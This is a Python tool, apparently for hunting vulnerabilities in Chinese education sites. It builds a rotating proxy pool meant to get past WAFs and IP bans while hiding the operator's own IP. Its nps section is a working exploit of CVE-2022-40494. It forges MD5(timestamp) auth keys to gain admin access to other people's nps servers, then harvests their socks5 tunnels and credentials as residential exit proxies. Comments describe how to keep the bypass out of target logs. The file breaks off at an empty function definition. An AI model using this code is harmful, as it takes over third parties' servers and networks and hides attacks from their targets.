#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
yuk1_proxy.py · 代理池 + 本地统一出口入口（127.0.0.1:10001）

═══ 统一口径（2026-10-02 起全场景适用）══════════════════════════════
挖洞时**不再逐个记代理地址**，一律套本地统一入口：

    curl -x http://127.0.0.1:10001 <目标URL>
    python yuk1_proxy.py serve          # 先起入口（后台常驻）

入口后端自动从池里挑活代理，转发失败自动换下一个重试——
对调用方是「一个固定地址 + 自动容错」，池子刷新对对话完全透明。
═══════════════════════════════════════════════════════════════════

用法：
  python yuk1_proxy.py serve [--port 10001] [--watch 120] [--auto-harvest 200 --auto-via <出口>]
      # 起统一入口：存活巡检 + 池子见底自动补采（--auto-via 让巡检/补采也不留本机 IP）
  python yuk1_proxy.py fetch [--cn]                         # 拉源落盘（--cn 只拉中国源）
  python yuk1_proxy.py check <url> [--cn-only] [--waf] [--limit 40] # 对目标验证（出口归属诊断 + 拦截判定）
  python yuk1_proxy.py get <url> [-X POST] [-d ...] [-H ...] # 不经 serve，直接轮转出枪
  python yuk1_proxy.py doctor <url>                         # 诊断本机出口 + 池子可用率
  python yuk1_proxy.py nps [--probe 300] [--skip-fofa] [--via 出口]  # nps 源采集（--via 让扫描不留本机 IP）

出口归属诊断（2026-10-02 新增 · 解决"代理池老掉链子"的根因）：
  check 会同时回答两件事——「能不能连」+「出口是不是中国 IP」。
  国内 edu 目标对境外/机房 IP 段默认 RST，只验连通性会把这类代理误判成可用，
  导致 check 通过、打起来全 000。**打国内目标必须看归属**。

付费住宅代理接入（打国内 edu 的正解）：
  把服务商给的代理写进 <数据目录>/paid.txt（一行一个 IP:PORT 或 user:pass@ip:PORT），
  fetch/check/serve 都会自动并入池子。住宅/移动 IP 是打 edu 唯一稳定的选择。

nps 源（默认开启 · 主源 · CVE-2022-40494 · 补国内 IP）：
  nps（ehang-io，Go 内网穿透）官方全版本未修：默认配置 auth_key 被注释 → 签名退化为
  MD5(时间戳)，任意请求带 ?auth_key=MD5(ts)&timestamp=ts 即管理员（web/controllers/base.go）。
  面板 /index/gettunnel/?type=socks5 列出全部 socks5 隧道端口，每条 = 一个 socks5 代理，
  出口在对端 npc 的网络（实测常见国内住宅电信/移动 IP）。nps 子命令自动：
  FOFA 拉候选 → 绕过探测 → 隧道枚举 → 端到端验证出网 → 并入 raw.txt/cn_raw.txt。
  主源优先级：paid.txt > nps_raw.txt > 公开源；fetch 合并时不会被公开源冲掉。
  设 YUK1_PROXY_ENABLE_NPS=0 可关闭该源。
  降痕口径：绕过参数放 POST body（URL 无签名，nginx 日志只见普通路径）；nps 自身不记
  登录/操作日志（源码核实）；--via 让整条采集链经代理出网（不留本机 IP）。
  ⚠️ 用别人的池子：连接时序与目标元数据对 nps 控制者可见；对外发包前先判归属（nps_meta.json）。

代理纪律（配 dig-scope「被封换出口阶梯」）：
  1. 登录态 Cookie / 长期凭据禁过免费代理（不可信中间人）；一次性测试凭据可以
  2. 同一代理 ≤3 枪轮转，别把代理 IP 也送进黑名单
  3. check 用首页/静态资源轻验证，别拿重口打验证
  4. **先判防护类型再换出口**：频率防护（整站 000、几十秒自愈）降频即可，
     换代理反而更糟（代理 IP 信誉差）；只有 IP 级封禁才需要换出口

环境变量：
  YUK1_PROXY_DATA         数据目录（默认 ~/.yuk1_proxy/data）
  YUK1_PROXY_UPSTREAM     本地上游代理（GitHub 类源用；默认自动探测常见端口，无则直连）
  YUK1_PROXY_ALLOW_DIRECT 池空时是否允许直连兜底（默认 1；置 0 → 回 502 不漏本机 IP）
  YUK1_PROXY_ENABLE_NPS   启用 nps 采集源（默认开启 1；设 0 关闭）
  YUK1_PROXY_FOFA_Q       fofa_q.py 位置（nps 源需要，本包不含）
"""
import argparse
import concurrent.futures as cf
import hashlib
import io
import json
import os
import random
import select
import socket
import socketserver
import subprocess
import sys
import threading
import time
import urllib.parse
import warnings
from pathlib import Path

import requests

__version__ = "1.2.0"

HOME = Path.home()
# 数据目录：env YUK1_PROXY_DATA 优先（客户端 env 注入），默认 ~/.yuk1_proxy/data
POOL_DIR = Path(os.environ.get("YUK1_PROXY_DATA", str(HOME / ".yuk1_proxy" / "data"))).expanduser()
RAW_FILE = POOL_DIR / "raw.txt"
OK_FILE = POOL_DIR / "ok.txt"
CN_RAW_FILE = POOL_DIR / "cn_raw.txt"
CN_OK_FILE = POOL_DIR / "cn_ok.txt"
PAID_FILE = POOL_DIR / "paid.txt"
NPS_RAW_FILE = POOL_DIR / "nps_raw.txt"      # nps 源采集的 socks5 代理（socks5h://[user:pass@]ip:port）
NPS_META_FILE = POOL_DIR / "nps_meta.json"   # 对应出口归属 / 客户端备注（归属先判用）
BLACK_FILE = POOL_DIR / "blacklist.json"     # 失败拉黑共享表（多进程/多 agent 共用）
POOL_DIR.mkdir(parents=True, exist_ok=True)

# ═══ 本地统一入口（全局统一口径：所有对话套这一个地址）═══
LOCAL_HOST = "127.0.0.1"
LOCAL_PORT = 10001

# 大端口口径：免费代理集中在这些端口；10001 段为本地统一入口侧的常见上游段
COMMON_PORTS = {80, 3128, 8080, 8081, 8888, 8000, 8008, 8443, 9999, 3129, 53281, 1080, 10001}

# ── 境外/通用免费源（打境外站、对无归属要求目标有效）──
SOURCES_DIRECT = [
    "https://proxyspace.pro/http.txt",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&ssl=all",
    "https://api.proxyscrape.com/v3/?request=getproxies&protocol=http&timeout=5000",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v2/get?type=http",
    "https://api.openproxylist.xyz/http.txt",
    "https://proxylist.geonode.com/api/proxy-list?protocols=http%2Chttps&limit=500&page=1&sort_by=lastSeen&sort_type=desc",
    "https://raw-proxy.info/api/v1/proxies?protocol=http&anonymity=elite",
]
SOURCES_GITHUB = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
    "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/http_proxies.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
]
# ── 中国/亚洲源（打国内 edu 目标专用 · 2026-10-02 扩充）──
# 说明：公开的中国 HTTP 代理极稀缺且寿命短（常 <10 分钟），所以
#   ① 这里只做「应急捞一把」，真正的稳定解是 paid.txt 里的住宅代理；
#   ② check --cn-only 会过滤出口归属，避免把境外源混进来。
SOURCES_CN = [
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://cdn.jsdelivr.net/gh/proxifly/free-proxy-list@main/proxies/countries/CN/data.txt",
    "https://cdn.jsdelivr.net/gh/proxifly/free-proxy-list@main/proxies/all/data.txt",
    "https://cdn.jsdelivr.net/gh/proxy4parsing/proxy-list@main/http.txt",
    "https://gh-proxy.com/https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
]
# ── 需要梯子的源（GitHub / jsdelivr 等）走的本地上游代理 ──
# 以前这里写死 7897，本机没开 Clash 就整组源静默失败。现在：
#   env YUK1_PROXY_UPSTREAM 优先（如 http://127.0.0.1:7890）；
#   否则探测常见本地代理端口；都没有 → 那些源改走直连（很多网络本就能直连 GitHub）。
UPSTREAM_ENV = os.environ.get("YUK1_PROXY_UPSTREAM", "").strip()
UPSTREAM_PORTS = (7897, 7890, 10809, 10808, 2080, 7891, 20171)
_UPSTREAM_CACHE = {"v": "unset"}   # "unset" / None / "http://127.0.0.1:PORT"


def upstream_proxy():
    """返回本地上游代理 URL（'http://127.0.0.1:PORT'）或 None（None=没有可用上游）。
    结果缓存：探测一次，之后不再重试（端口不会中途冒出来）。"""
    if _UPSTREAM_CACHE["v"] != "unset":
        return _UPSTREAM_CACHE["v"]
    val = None
    if UPSTREAM_ENV:
        val = UPSTREAM_ENV if "://" in UPSTREAM_ENV else f"http://{UPSTREAM_ENV}"
    else:
        for port in UPSTREAM_PORTS:
            try:
                s = socket.create_connection(("127.0.0.1", port), timeout=0.3)
                s.close()
                val = f"http://127.0.0.1:{port}"
                break
            except Exception:
                continue
    _UPSTREAM_CACHE["v"] = val
    return val


# 直连兜底开关：池空/全挂时是否允许用本机 IP 直连（保入口永不失效，但会漏本机 IP）。
# env YUK1_PROXY_ALLOW_DIRECT=0 关闭 → 此时返回 502，宁可失败也不露 IP。
ALLOW_DIRECT = os.environ.get("YUK1_PROXY_ALLOW_DIRECT", "1").strip().lower() not in ("0", "false", "no")

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
]
UA = UA_POOL[0]   # 兼容旧引用（shoot 等固定头）


def _session(direct=True):
    """独立会话：direct=True 不读系统代理（绝不干扰本机 Clash）；False 显式走本地上游代理
    （没探测到上游就自动退回直连，不再像以前那样静默失败）。
    UA 每次随机（降低固定指纹，对 WAF 与留痕都友好）。"""
    s = requests.Session()
    s.trust_env = False
    s.headers.update({"User-Agent": random.choice(UA_POOL)})
    if not direct:
        up = upstream_proxy()
        if up:
            s.proxies.update({"http": up, "https": up})
    return s


def _parse_lines(text, src=""):
    """从源文本提 IP:PORT；geonode 是 JSON 单独解析。"""
    rows = []
    if "geonode" in src:
        try:
            for d in json.loads(text).get("data", []):
                ip, port = d.get("ip", ""), str(d.get("port", ""))
                if ip and port.isdigit():
                    rows.append(f"{ip}:{port}")
        except Exception:
            pass
        return rows
    for l in text.splitlines():
        l = l.strip()
        if not l or l.startswith("#"):
            continue
        # 兼容 user:pass@ip:port 形态（付费代理）
        if "@" in l:
            l = l.rsplit("@", 1)[1]
        if l.startswith("["):   # [ipv6]:port
            head, sep, port = l[1:].rpartition("]:")
            if sep and port.isdigit() and 0 < int(port) < 65536:
                rows.append(f"[{head}]:{port}")
            continue
        head, _, port = l.rpartition(":")
        if head.replace(".", "").isdigit() and port.isdigit() and 0 < int(port) < 65536:
            rows.append(f"{head}:{port}")
    return rows


# ══════════════════════════════════════════════════════════════════
# 出口归属诊断：打国内 edu 的关键判据
# ══════════════════════════════════════════════════════════════════
_GEO_CACHE = {}
_GEO_LOCK = threading.Lock()


def geo_of(ip):
    """查 IP 归属国家，返回 (country_code, country, isp)。失败返回 (None,None,None)。"""
    with _GEO_LOCK:
        if ip in _GEO_CACHE:
            return _GEO_CACHE[ip]
    code = country = isp = None
    try:
        r = _session().get(f"http://ip-api.com/json/{ip}?lang=zh-CN", timeout=6)
        if r.status_code == 200:
            d = r.json()
            code, country, isp = d.get("countryCode"), d.get("country"), d.get("isp")
    except Exception:
        pass
    with _GEO_LOCK:
        _GEO_CACHE[ip] = (code, country, isp)
    return code, country, isp


def is_cn_ip(ip):
    """私网段直接视为本机（直连），公网段查归属。"""
    if _is_private_ip(ip):
        return True
    code, _, _ = geo_of(ip)
    return code == "CN"


def _is_private_ip(ip):
    """RFC1918/回环/0.0.0.0 段判定（IPv4）；IPv6 私网交给 geo_of 判。"""
    parts = str(ip).split(".")
    if len(parts) != 4:
        return False
    try:
        a, b = int(parts[0]), int(parts[1])
    except ValueError:
        return False
    return (a == 127 or a == 10 or a == 0 or (a == 192 and b == 168)
            or (a == 172 and 16 <= b <= 31))


def _geo_batch(ips, chunk=100):
    """批量查归属（ip-api /batch，100 个/次）写入 _GEO_CACHE；失败也写空结果防止串行重试。"""
    ips = [ip for ip in dict.fromkeys(ips) if ip]
    for i in range(0, len(ips), chunk):
        part = ips[i:i + chunk]
        data = []
        try:
            r = _session().post("http://ip-api.com/batch?lang=zh-CN",
                                json=[{"query": ip} for ip in part], timeout=20)
            if r.status_code == 200:
                data = r.json()
        except Exception:
            pass
        by_ip = {}
        if isinstance(data, list):
            for d in data:
                if isinstance(d, dict) and d.get("query"):
                    by_ip[d["query"]] = (d.get("countryCode"), d.get("country"), d.get("isp"))
        with _GEO_LOCK:
            for ip in part:
                _GEO_CACHE[ip] = by_ip.get(ip, (None, None, None))


# ══════════════════════════════════════════════════════════════════
# 源拉取
# ══════════════════════════════════════════════════════════════════
def fetch_sources(limit_each=300, cn_only=False):
    """多源拉取 → 去重 → 大端口优先排序落盘。cn_only=True 只落中国源。"""
    POOL_DIR.mkdir(parents=True, exist_ok=True)
    sources = SOURCES_CN if cn_only else (SOURCES_CN + SOURCES_DIRECT + SOURCES_GITHUB)
    seen, out, dead = set(), [], 0
    no_up_warned = [False]
    for src in sources:
        needs_up = ("githubusercontent" in src) or ("gh-proxy" in src) or ("jsdelivr" in src)
        up = upstream_proxy() if needs_up else None
        try:
            r = _session(direct=not needs_up).get(src, timeout=(4, 12))
            rows = _parse_lines(r.text, src)
        except Exception as e:
            dead += 1
            if needs_up and not up and not no_up_warned[0]:
                no_up_warned[0] = True
                print("[!] 有源需要梯子但没探测到本地代理端口（已按直连重试）。"
                      "要启用请设 YUK1_PROXY_UPSTREAM=http://127.0.0.1:<端口>", flush=True)
            tag = ("上游" if up else "直连") if needs_up else "直连"
            print(f"[-] {src.split('/')[2][:40]} ({tag}): {type(e).__name__}", flush=True)
            continue
        got = 0
        for l in rows:
            if l not in seen:
                seen.add(l)
                out.append(l)
                got += 1
            if got >= limit_each:
                break
        print(f"[+] {len(rows):>5} rows from {src.split('/')[2][:40]}", flush=True)
        time.sleep(0.3)

    # 并入 nps 主源（排公开源前）与付费代理（自备最高优先）；公开源刷新不会冲掉它们
    nps = load_file(NPS_RAW_FILE)
    paid = load_file(PAID_FILE)
    paid_set, nps_set = set(paid), set(nps)
    out = (paid + [p for p in nps if p not in paid_set]
           + [p for p in out if p not in paid_set and p not in nps_set])

    # 中国源池：只保留中国 IP（私网段 + CN 归属）；批量查归属，避免串行打 ip-api 被限流
    if cn_only:
        need = []
        for p in out:
            h = parse_entry(p)[1]
            if not _is_private_ip(h) and h not in _GEO_CACHE:
                need.append(h)
        if need:
            _geo_batch(need)
        out = [p for p in out if is_cn_ip(parse_entry(p)[1])]
        print(f"[*] 中国源过滤后: {len(out)} 条")

    out.sort(key=lambda p: (0 if p in paid_set else 1 if p in nps_set else 2,
                            0 if parse_entry(p)[2] in COMMON_PORTS else 1))
    target = CN_RAW_FILE if cn_only else RAW_FILE
    _write_atomic(target, "\n".join(out))
    pref = sum(1 for p in out if parse_entry(p)[2] in COMMON_PORTS)
    print(f"[*] total unique: {len(out)}（付费 {len(paid)} 条 / nps {len(nps)} 条，大端口 {pref} 条）"
          f"→ {target}（死源 {dead}）")
    return out


def load_file(path):
    if not Path(path).exists():
        return []
    return [l.strip() for l in io.open(path, encoding="utf-8") if l.strip() and not l.startswith("#")]


def _write_atomic(path, text):
    """原子写：临时文件 + os.replace，避免多进程并发把池文件写坏。"""
    p = Path(path)
    tmp = p.with_name(p.name + f".tmp.{os.getpid()}")
    tmp.write_text(text, encoding="utf-8")
    os.replace(tmp, p)


GEO_URL = "http://ip-api.com/json/?lang=zh-CN"


def parse_entry(p):
    """池条目 → (scheme, host, port, user, pw)。
    支持 ip:port（HTTP 代理）与 socks5h://[user:pass@]ip:port（nps 源）。
    """
    scheme, e = "http", p
    if e.startswith("socks5h://") or e.startswith("socks5://"):
        scheme, e = "socks5", e.split("://", 1)[1]
    elif e.startswith("http://") or e.startswith("https://"):
        e = e.split("://", 1)[1]
    user = pw = None
    if "@" in e:
        cred, _, e = e.rpartition("@")
        if ":" in cred:
            user, pw = cred.split(":", 1)
        else:
            user = cred
        user = urllib.parse.unquote(user)
        pw = urllib.parse.unquote(pw) if pw is not None else None
    host, _, port = e.rpartition(":")
    if host.startswith("[") and host.endswith("]"):
        host = host[1:-1]
    try:
        port = int(port)
    except ValueError:
        port = 0
    return scheme, host, port, user, pw


def entry_to_proxies(p):
    """池条目 → requests 的 proxies dict（带 http:// 前缀的也兼容）。"""
    if p.startswith(("socks5h://", "socks5://", "http://", "https://")):
        return {"http": p, "https": p}
    return {"http": f"http://{p}", "https": f"http://{p}"}


# ── 使用期自愈：失败拉黑（进程内 + 磁盘共享）+ serve 定时巡检（重写 ok 池）──
_BLACK = {}          # 条目 -> 解禁时间戳
_BLACK_LOCK = threading.Lock()
BLACK_TTL = 600      # 秒；巡检复验成功会提前解禁
WATCH_URL = "http://www.baidu.com/"


def _black_reload():
    """把磁盘共享黑名单并入内存（多进程/多 agent 看得见彼此的拉黑）。"""
    try:
        d = json.load(open(BLACK_FILE, encoding="utf-8"))
    except Exception:
        return
    if not isinstance(d, dict):
        return
    now = time.time()
    with _BLACK_LOCK:
        for k, ts in d.items():
            if isinstance(ts, (int, float)) and ts > now:
                _BLACK[k] = max(_BLACK.get(k, 0), ts)


def _black_save(removed=None):
    try:
        try:
            d = json.load(open(BLACK_FILE, encoding="utf-8"))
        except Exception:
            d = {}
        now = time.time()
        merged = {k: v for k, v in d.items()
                  if k != removed and isinstance(v, (int, float)) and v > now}
        with _BLACK_LOCK:
            merged.update({k: v for k, v in _BLACK.items() if v > now})
        _write_atomic(BLACK_FILE, json.dumps(merged, ensure_ascii=False))
    except Exception:
        pass


def blacklist_add(entry, ttl=BLACK_TTL):
    with _BLACK_LOCK:
        _BLACK[entry] = time.time() + ttl
    _black_save()
    print(f"[prune] {entry} 失败拉黑 {ttl}s", file=sys.stderr, flush=True)


def blacklist_clear(entry):
    with _BLACK_LOCK:
        _BLACK.pop(entry, None)
    _black_save(removed=entry)


def filter_pool(pool):
    _black_reload()
    now = time.time()
    with _BLACK_LOCK:
        return [p for p in pool if _BLACK.get(p, 0) < now]


# ── WAF/拦截判定（出枪自动换出口用）──
# 只收「换出口有意义」的码：403/406/418/420 是 WAF 与风控的典型应答，429 是限流。
# 明确排除：
#   405 Method Not Allowed —— 服务端在正常回答「方法不对」，换出口没用，改方法才有用；
#   500/502/503/504        —— 目标侧故障，与出口无关，换出口只会白烧代理。
BLOCK_STATUS = {403, 406, 418, 420, 429}
# 强拦截特征：出现即视为拦截页
BLOCK_MARKS = ("拦截", "封禁", "禁止访问", "访问受限", "access denied", "blocked",
               "web application firewall", "人机验证", "安全验证",
               "just a moment", "checking your browser")
# 弱特征：很多正常登录/注册页也带这些词，只在短页（<8KB）上判拦截，避免误伤好出口
WEAK_BLOCK_MARKS = ("验证码", "captcha")


def looks_blocked(status, text=""):
    """响应是否像 WAF/风控拦截页（换出口重试的判据）。"""
    if status in BLOCK_STATUS:
        return True
    t = (text or "")[:4000].lower()
    if any(m in t for m in BLOCK_MARKS):
        return True
    return len(text or "") < 8192 and any(m in t for m in WEAK_BLOCK_MARKS)


# 目标侧故障码：见到就停手报错，别拿代理池去刷
TARGET_ERR_STATUS = {500, 502, 503, 504}


def is_target_error(status):
    """目标侧故障（非出口问题）：换出口无意义，应直接把响应交还给调用方。"""
    return status in TARGET_ERR_STATUS


_DIRECT_TS = [0.0]


def _log_direct(target, extra=""):
    """直连兜底审计：漏本机 IP 的事件留痕（10s 内只记一条，防刷屏）。"""
    now = time.time()
    if now - _DIRECT_TS[0] > 10:
        _DIRECT_TS[0] = now
        if ALLOW_DIRECT:
            print(f"[direct] {extra}直连兜底（本机 IP 已暴露）: {target}", file=sys.stderr, flush=True)
        else:
            print(f"[direct] {extra}池内无可用出口，直连兜底已禁用 → 返回 502: {target}",
                  file=sys.stderr, flush=True)


# ══════════════════════════════════════════════════════════════════
# 验证
# ══════════════════════════════════════════════════════════════════
def check_one(proxy, url, timeout, need_cn=False, waf=False):
    """验证一个代理：能连 + （可选）出口是否中国 IP、（可选）响应是否被 WAF 拦截。
    出口归属一律按「经代理看到的出口 IP」判（轮换/隧道型付费代理入口≠出口，不能看入口 IP）。"""
    try:
        s = _session()
        s.proxies.update(entry_to_proxies(proxy))
        r = s.get(url, timeout=(6, timeout), allow_redirects=True)
        if r.status_code >= 500 or len(r.content) == 0:
            return None
        if waf and looks_blocked(r.status_code, r.text):
            return None
        geo = ""
        if need_cn:
            code = country = isp = None
            try:
                d = s.get(GEO_URL, timeout=(6, timeout)).json()
                code, country, isp = d.get("countryCode"), d.get("country"), d.get("isp")
            except Exception:
                pass
            if code is None:
                code, country, isp = geo_of(parse_entry(proxy)[1])
            if code != "CN":
                return None
            geo = f"{country}/{isp}"
        return (proxy, r.status_code, geo)
    except Exception:
        return None


def check(url, limit=40, timeout=6, workers=30, cn_only=False, pool_file=None, waf=False):
    """对目标并发验证（paid > nps 主源 > 其它），可用项写 ok.txt / cn_ok.txt。
    waf=True 时把 WAF 拦截页（403/429/验证码页等）视为不可用——用于找「真能打该目标」的出口。"""
    pf = Path(pool_file) if pool_file else (CN_RAW_FILE if cn_only else RAW_FILE)
    of = CN_OK_FILE if cn_only else OK_FILE
    if not pf.exists():
        print(f"[!] {pf.name} 不存在，先跑 fetch{' --cn' if cn_only else ''}")
        return []
    rows = load_file(pf)
    paid = load_file(PAID_FILE)
    nps = load_file(NPS_RAW_FILE)
    paid_set, nps_set = set(paid), set(nps)
    rest = [p for p in rows if p not in paid_set and p not in nps_set]
    rows = (paid + nps + rest)[: max(limit * 5, 300)]
    print(f"[*] checking {len(rows)} proxies against {url} "
          f"(workers={workers}, need_cn={cn_only})")
    ok = []
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = {ex.submit(check_one, p, url, timeout, cn_only, waf): p for p in rows}
        done = 0
        for fut in cf.as_completed(futs):
            done += 1
            if done % 60 == 0:
                print(f"    {done}/{len(futs)} checked, {len(ok)} alive", flush=True)
            res = fut.result()
            if res:
                ok.append(res)
                if len(ok) >= limit:
                    for f in futs:
                        f.cancel()
                    break
    proxies = [r[0] for r in ok]
    for p in proxies:
        blacklist_clear(p)
    proxies.sort(key=lambda p: (0 if p in paid_set else 1 if p in nps_set else 2,
                                0 if parse_entry(p)[2] in COMMON_PORTS else 1))
    if proxies:
        _write_atomic(of, "\n".join(proxies))
    else:
        print(f"[!] 本轮 0 存活，保留旧 {of.name}（不清空）")
    cn_hit = sum(1 for r in ok if r[2])
    print(f"[*] alive: {len(proxies)}（其中确认中国出口 {cn_hit}）-> {of}")
    return proxies


# ══════════════════════════════════════════════════════════════════
# nps 源：CVE-2022-40494 鉴权绕过 → 采集面板内 socks5 隧道端口（2026-10-05 实测打通）
# ══════════════════════════════════════════════════════════════════
# 原理：nps.conf 默认 #auth_key=test 被注释 → configKey="" → auth_key=MD5(时间戳) 即过
# web/controllers/base.go 的 Prepare() 校验，直取管理员会话（官方全版本未修，PR#1091 挂着）。
# 面板 /index/gettunnel/?type=socks5 列出全部 socks5 隧道：每条隧道的「服务器端口」
# 就是 socks5 代理，出口在对端 npc 的网络（实测=国内住宅电信/移动）。仅对端在线可用。
# ⚠️ 用别人的池子：连接时序/目标元数据对 nps 控制者全裸；对外发包前先判归属。
# nps 采集源门控：默认开启（主源）；YUK1_PROXY_ENABLE_NPS=0/false/no 可关闭
NPS_ENABLED = os.environ.get("YUK1_PROXY_ENABLE_NPS", "1").strip().lower() not in ("0", "false", "no", "off")
NPS_SOCKS5_TUNNEL_API = "/index/gettunnel/"
NPS_CLIENT_LIST_API = "/client/list/"

SCAN_VIA = None      # 采集链出口（None=直连）；nps_harvest(via=...) 设置：
                     #   ip:port / http://ip:port / socks5h://[u:p@]ip:port
                     #   设置后探测/枚举/greeting/端到端校验全程经它出网（对方只见 via 的 IP）


def _via_socket(via, host, port, timeout=10):
    """经 via 代理建一条到 host:port 的 TCP（http 用 CONNECT / socks5 用握手）。失败 None。"""
    scheme, v_host, v_port, v_user, v_pw = parse_entry(via)
    if not v_host or not v_port:
        return None
    try:
        s = socket.create_connection((v_host, v_port), timeout=timeout)
    except Exception:
        return None
    s.settimeout(timeout)
    try:
        if scheme == "socks5":
            if not _socks5_handshake(s, host, port, v_user, v_pw):
                s.close()
                return None
        else:
            s.sendall((f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n\r\n").encode())
            head = s.recv(1024)
            if b" 200 " not in head.split(b"\r\n")[0]:
                s.close()
                return None
        return s
    except Exception:
        try:
            s.close()
        except Exception:
            pass
        return None


def _nps_api(base, path, timeout=8, **params):
    """带 auth_key 绕过参数打 nps Web API；返回 (json, err)。
    参数放 POST body：URL 里不出现签名（对方前置 nginx/访问日志只见 /client/list/ 这种普通路径）；
    SCAN_VIA 设置时经其出网（不给对方留本机 IP）。"""
    ts = int(time.time())
    form = {"auth_key": hashlib.md5(str(ts).encode()).hexdigest(), "timestamp": ts}
    form.update(params)
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            s = _session()
            if SCAN_VIA:
                s.proxies.update(entry_to_proxies(SCAN_VIA))
            r = s.post(base.rstrip("/") + path, data=form, timeout=timeout,
                       allow_redirects=False, verify=False)
    except Exception as e:
        return None, type(e).__name__
    if r.status_code != 200:
        return None, f"HTTP{r.status_code}"
    try:
        return r.json(), ""
    except Exception:
        return None, "non-json"


def _nps_probe_bypass(cand):
    host, _ = cand
    d, _err = _nps_api(host, NPS_CLIENT_LIST_API, offset=0, limit=100)
    if isinstance(d, dict) and "rows" in d:
        return cand, d
    return cand, None


def _nps_collect(cand):
    """命中主机 → socks5 端点（含对端在线标志与账密）。"""
    host, ip = cand
    srv = ip or host.split("://")[-1].split(":")[0]
    eps = []
    t, _err = _nps_api(host, NPS_SOCKS5_TUNNEL_API, timeout=10, offset=0, limit=1000, type="socks5")
    if t is None:
        return eps
    for row in (t.get("rows") or []):
        c = row.get("Client") or {}
        cnf = c.get("Cnf") or {}
        user, pw = cnf.get("U") or "", cnf.get("P") or ""
        ma = row.get("MultiAccount")
        if isinstance(ma, dict) and not user:
            am = ma.get("AccountMap") or {}
            if am:
                user = next(iter(am))
                pw = am.get(user) or ""
        try:
            port = int(row.get("Port") or 0)
        except (TypeError, ValueError):
            continue
        if port:
            eps.append({"srv": srv, "port": port, "online": bool(c.get("IsConnect")),
                        "user": user, "pw": pw, "addr": c.get("Addr") or "",
                        "remark": c.get("Remark") or ""})
    return eps


def _nps_entry(ep):
    cred = ""
    if ep.get("user"):
        cred = (urllib.parse.quote(str(ep["user"]), safe="") + ":"
                + urllib.parse.quote(str(ep.get("pw") or ""), safe="") + "@")
    return f"socks5h://{cred}{ep['srv']}:{ep['port']}"


def _nps_greeting(ep):
    """socks5 greeting 预筛：应答≠可用（离线对端也应答），只用于砍全死端口；
    SCAN_VIA 设置时经其建立连接。"""
    try:
        if SCAN_VIA:
            s = _via_socket(SCAN_VIA, ep["srv"], ep["port"])
            if s is None:
                return None
        else:
            s = socket.create_connection((ep["srv"], ep["port"]), timeout=5)
    except Exception:
        return None
    try:
        s.settimeout(5)
        s.sendall(b"\x05\x01\x00")
        d = s.recv(8)
        if len(d) >= 2 and d[0] == 5:
            return d[1]
    except Exception:
        pass
    finally:
        s.close()
    return None


def _nps_validate(ep):
    """端到端验证：真发请求经 socks5 出网（出口 IP 即对端网络）。
    SCAN_VIA 设置时走两跳：via → 候选 socks5 → ip-api（全程不暴露本机 IP）。"""
    entry = _nps_entry(ep)
    if SCAN_VIA:
        s = _via_socket(SCAN_VIA, ep["srv"], ep["port"], timeout=12)
        if s is None:
            return None
        buf = b""
        try:
            s.settimeout(15)
            if not _socks5_handshake(s, "ip-api.com", 80, ep.get("user") or None, ep.get("pw") or None):
                s.close()
                return None
            s.sendall(b"GET /json/?lang=zh-CN HTTP/1.1\r\nHost: ip-api.com\r\n"
                      b"User-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n")
            while len(buf) < 65536:
                try:
                    d = s.recv(8192)
                except Exception:
                    break
                if not d:
                    break
                buf += d
        finally:
            try:
                s.close()
            except Exception:
                pass
        try:
            body = buf.split(b"\r\n\r\n", 1)[-1]
            lo, hi = body.find(b"{"), body.rfind(b"}")
            if lo < 0 or hi <= lo:
                return None
            d = json.loads(body[lo:hi + 1].decode("utf-8", "replace"))
        except Exception:
            return None
        if d.get("status") == "success":
            return entry, d.get("query"), d.get("countryCode"), d.get("isp"), ep
        return None
    try:
        s2 = _session()
        s2.proxies.update(entry_to_proxies(entry))
        d = s2.get(GEO_URL, timeout=(6, 12)).json()
        if d.get("status") == "success":
            return entry, d.get("query"), d.get("countryCode"), d.get("isp"), ep
    except Exception:
        pass
    return None


def _fofa_q_path():
    """定位 fofa_q.py：env YUK1_PROXY_FOFA_Q 优先，否则找脚本同目录。找不到返回 None。
    （fofa_q.py 不随本工具包分发，需自备：它负责把 FOFA 查询落到本地 JSON。）"""
    fq_env = os.environ.get("YUK1_PROXY_FOFA_Q", "").strip()
    fq = Path(fq_env).expanduser() if fq_env else Path(__file__).resolve().parent / "fofa_q.py"
    return fq if fq.exists() else None


def _fofa_pull(queries, size, tag):
